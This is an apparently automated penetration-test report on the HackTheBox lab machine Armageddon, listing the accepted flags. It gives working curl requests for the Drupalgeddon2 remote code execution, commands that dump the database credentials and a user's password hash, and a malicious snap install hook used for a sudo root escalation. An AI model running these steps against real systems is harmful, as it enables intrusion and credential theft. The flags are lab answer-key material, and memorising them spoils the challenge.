# Armageddon (HTB machine 323)

- **Difficulty** 39 (Easy), Linux
- **Started** 2026-11-27T01:10:21Z, IP `10.129.48.89`
- **ArTeX task** 84
- **User flag** `c89c74619eece226bae72724aa7a2f47` — accepted
- **Root flag** `2145053d6a597dbdbf859f9ef5a3e4de` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 140 blobs referencing `10.129.48.89`.
- ArTeX task `84`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Drupalgeddon2 (CVE-2018-7600) unauthenticated remote code execution (finding #164, `rce`)
  - **high** — Root privilege escalation via sudo NOPASSWD /usr/bin/snap install * with malicious snap install hook (finding #165, `privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.48.89 port 80/tcp (22/tcp SSH is a separate service used later in the chain). (finding #164)
- Software: Drupal 7 core 7.56 (CHANGELOG.txt: Drupal 7.56, 2017-06-21; X-Generator: Drupal 7), served by Apache/2.4.6 (CentOS) PHP/5.4.16. (finding #164)
- Endpoints/parameters: POST /?q=user/password with name[#post_render][], name[#type], name[#markup] (form poisoning) followed by POST /?q=file/ajax/name/%23value/<form_build_id> (trigger). (finding #164)
- Preconditions: none — unauthenticated. Clean URLs are disabled, so all routes must use the ?q= form. (finding #164)
- Asset: 10.129.48.89 / armageddon.htb (Linux armageddon.htb 3.10.0-1160.6.1.el7.x86_64) (finding #165)
- Interface: SSH (tcp/22), interactive shell as brucetherealadmin (finding #165)
- Misconfigured rule: (root) NOPASSWD: /usr/bin/snap install * in sudoers (finding #165)
- Software: snap 2.47.1-1.el7, snapd 2.47.1-1.el7, series 16, centos 7 (finding #165)
- Prerequisite: Password for brucetherealadmin (recovered from the Drupal 7.56 sites/default/settings.php via the CVE-2018-7600 RCE, finding #164) (finding #165)
- Attacker requirement: Write access to a home directory (/home/brucetherealadmin) plus /usr/sbin/mksquashfs (mode 0755 root:root) on the target (finding #165)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #164 (critical, `rce`) — Drupalgeddon2 (CVE-2018-7600) unauthenticated remote code execution**
- **Enumeration / affected scope:** (1) Asset: 10.129.48.89 port 80/tcp (22/tcp SSH is a separate service used later in the chain). (2) Software: Drupal 7 core 7.56 (CHANGELOG.txt: Drupal 7.56, 2017-06-21; X-Generator: Drupal 7), served by Apache/2.4.6 (CentOS) PHP/5.4.16. (3) Endpoints/parameters: POST /?q=user/password with name[#post_render][], name[#type], name[#markup] (form poisoning) followed by POST /?q=file/ajax/name/%23value/<form_build_id> (trigger). (4) Preconditions: none — unauthenticated. Clean URLs are disabled, so all routes must use the ?q= form.
- **Attack path:** The Drupal 7.56 site at http://10.129.48.89/ (HackTheBox "Armageddon") is unpatched against Drupalgeddon2 (CVE-2018-7600): an unauthenticated attacker can inject #post_render / #type / #markup properties into the cached user/password form and have PHP's passthru() run arbitrary OS commands as the web server user apache (uid=48).
- **Key reproduction steps:** (1) Confirm the version and stack: curl -s --noproxy '*' http://10.129.48.89/CHANGELOG.txt | head -3 curl -si --noproxy '*' http://10.129.48.89/ | head -12 → Server: Apache/2.4.6 (CentOS) PHP/5.4.16, X-Generator: Drupal 7. (2) Stage 1 — poison the user/password form so its name element is a markup element rendered by passthru: curl -si --noproxy '*' -X POST \ 'http://10.129.48.89/?q=user/password&name%5B%23post_render%5D%5B%5D=passthru&name%5B%23type%5D=markup&name%5B%23markup%5D=id%3Bhostname%3Buname%20-a' \ The HTML response contains the cache key in <input type="hidden" name="form_build_id" value="form-XXXX" />. (3) Stage 2 — trigger rendering of the poisoned cached form (form-XXXX from step 2): curl -s --noproxy '*' -X POST \ 'http://10.129.48.89/?q=file/ajax/name/%23value/form-XXXX' \ The command's stdout is prepended to the JSON body. (4) Repeat with any command (e.g. cat sites/default/settings.php, mysql -u drupal -pdrupaluser drupal -e "select uid,name,pass from users") to read files and the database.
- **Outcome / measured impact:** All of the following was executed live against 10.129.48.89: Command execution confirmed: id; hostname; uname -a returned uid=48(apache) gid=48(apache) groups=48(apache), armageddon.htb, and the kernel string Linux armageddon.htb 3.10.0-1160.6.1.el7.x86_64 ... (step 39041). File read: sites/default/settings.php (26,565 bytes) was dumped through the same channel; excerpted DB settings show 'database' => 'drupal', 'username' => 'drupaluser' (steps 39047, 39051). Data extraction: a query against the users table returned 2 rows — 0 | | (anonymous) and 1 | brucetherealadmin | $S$DgL2gjv6ZtxBo6CdqZEyJuBphBmrCqIV6W97.oOsUf1xAhaadURt (step 39059). Defense in place: none blocked the exploit. Early attempts using the stock paths (/user/register, /user/login) hit Apache 404s because clean URLs are disabled; switching every request to the /?q=... route made the two-stage poison/trigger work on the first try. Limit of measurement: the number of reachable tenants/tables was not enumerated — one database (drupal) and one application were confirmed. Impact is stated as observed, not as an inventory.

**Finding #165 (high, `privilege_escalation`) — Root privilege escalation via sudo NOPASSWD /usr/bin/snap install * with malicious snap install hook**
- **Enumeration / affected scope:** (1) Asset: 10.129.48.89 / armageddon.htb (Linux armageddon.htb 3.10.0-1160.6.1.el7.x86_64) (2) Interface: SSH (tcp/22), interactive shell as brucetherealadmin (3) Misconfigured rule: (root) NOPASSWD: /usr/bin/snap install * in sudoers (4) Software: snap 2.47.1-1.el7, snapd 2.47.1-1.el7, series 16, centos 7 (5) Prerequisite: Password for brucetherealadmin (recovered from the Drupal 7.56 sites/default/settings.php via the CVE-2018-7600 RCE, finding #164) (6) Attacker requirement: Write access to a home directory (/home/brucetherealadmin) plus /usr/sbin/mksquashfs (mode 0755 root:root) on the target
- **Attack path:** The low-privilege account brucetherealadmin on Armageddon (10.129.48.89, armageddon.htb) is granted a passwordless sudo rule for /usr/bin/snap install *. Because snap install is run as root and executes a snap's meta/hooks/install hook with root privileges, an attacker controlling a local snap file can execute arbitrary code as root — full local privilege escalation from uid 1000 to uid 0, demonstrated by reading /root/root.txt.
- **Key reproduction steps:** (1) Obtain a shell as brucetherealadmin (in this engagement: SSH with password <password omitted>, read from Drupal's settings.php through the Drupalgeddon2 RCE). (2) Confirm the sudo grant: sudo -n -l → User brucetherealadmin may run the following commands on armageddon: (root) NOPASSWD: /usr/bin/snap install * (3) Build a minimal snap tree locally containing a root hook: #!/bin/sh id > /var/snap/hacky/current/hookid 2>&1 cp /root/root.txt /var/snap/hacky/current/rootflag 2>&1 chmod -R 755 /var/snap/hacky 2>&1 (4) Upload meta/ to /home/brucetherealadmin/sb/ (SFTP), preserving mode 0755 on the hook. (5) Pack it on the target (the version of mksquashfs matters): /usr/sbin/mksquashfs ~/sb ~/hacky12.snap -noappend -comp gzip (6) Install it with sudo, allowing devmode (required, and permitted by the * in the sudo rule): sudo -n /usr/bin/snap install --dangerous --devmode /home/brucetherealadmin/hacky12.snap → hacky 1.2 installed (7) Read the hook's root output from the snap data directory (world-readable because the hook chmods it): head -5 /var/snap/hacky/x1/hookid → uid=0(root) ... cat /var/snap/hacky/current/rootflag → <hex omitted>
- **Outcome / measured impact:** Hook execution as root: 1 of 3 packaged snap builds produced directly observable root output; of the 3 installs, 2 completed installs successfully ("snap changed" state Done, snap listed by snap list) but their hook side-effects landed in namespaces the unprivileged user could not read (snap-private /tmp, and $HOME inside the hook being root's home) — see "Evidence", attempts 1–3. Root proof, per successful build: id written by the hook reads uid=0(root) gid=0(root) groups=0(root) context=system_u:system_r:unconfined_service_t:s0 — 1/1 hook executions confirmed uid 0. Data actually extracted: /root/root.txt copied verbatim through the root hook, yielding the 32-hex-character root flag (1 of 1 root-only file targeted was successfully read, 33 bytes incl. newline, owner root:root). Defense blocking summary: the only gate encountered was snapd's own confinement check (error: snap "/home/brucetherealadmin/hacky.snap" requires devmode or confinement override), bypassed by the --devmode flag which the sudo rule permits because of the trailing wildcard; the sudo rule itself required no password (sudo -n succeeded). Basis: executed live against the target over SSH (paramiko) — a non-HTTP channel, therefore no HTTP traffic is bound to this finding (traffic_count = 0, version = 0); all proof below is verbatim SSH command output captured during the run.

### Privilege escalation

- **Finding #165 (high) — Root privilege escalation via sudo NOPASSWD /usr/bin/snap install * with malicious snap install hook:** The low-privilege account brucetherealadmin on Armageddon (10.129.48.89, armageddon.htb) is granted a passwordless sudo rule for /usr/bin/snap install *. Because snap install is run as root and executes a snap's meta/hooks/install hook with root privileges, an attacker controlling a local snap file can execute arbitrary code as root — full local privilege escalation from uid 1000 to uid 0, demonstrated by reading /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 323).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=84` has status `done`, completed `2026-11-27T01:18:14.924848+00:00`.
- Findings recorded for this task: 2 (finding IDs #164, #165).

### Source references

- Queue entry: `notes/queue.json` (id 323, slug `armageddon-323`, state `solved`, retired `true`).
- Task record: `data/tasks/84/` (39 files; task name `HTB Armageddon (10.129.48.89)`).
- Local ARTEX task DB findings: #164, #165.
- Captured transcripts: `data/transcripts/conv-165.jsonl`, `data/transcripts/conv-166.jsonl`, `data/transcripts/exp84-planner.jsonl`, `data/transcripts/exp84-worker-i1093.jsonl`, `data/transcripts/exp84-worker-i1102.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 140 blobs referencing `10.129.48.89`.
- Historical ARTEX run log: `.work/logs/box-323.log` (main checkout).
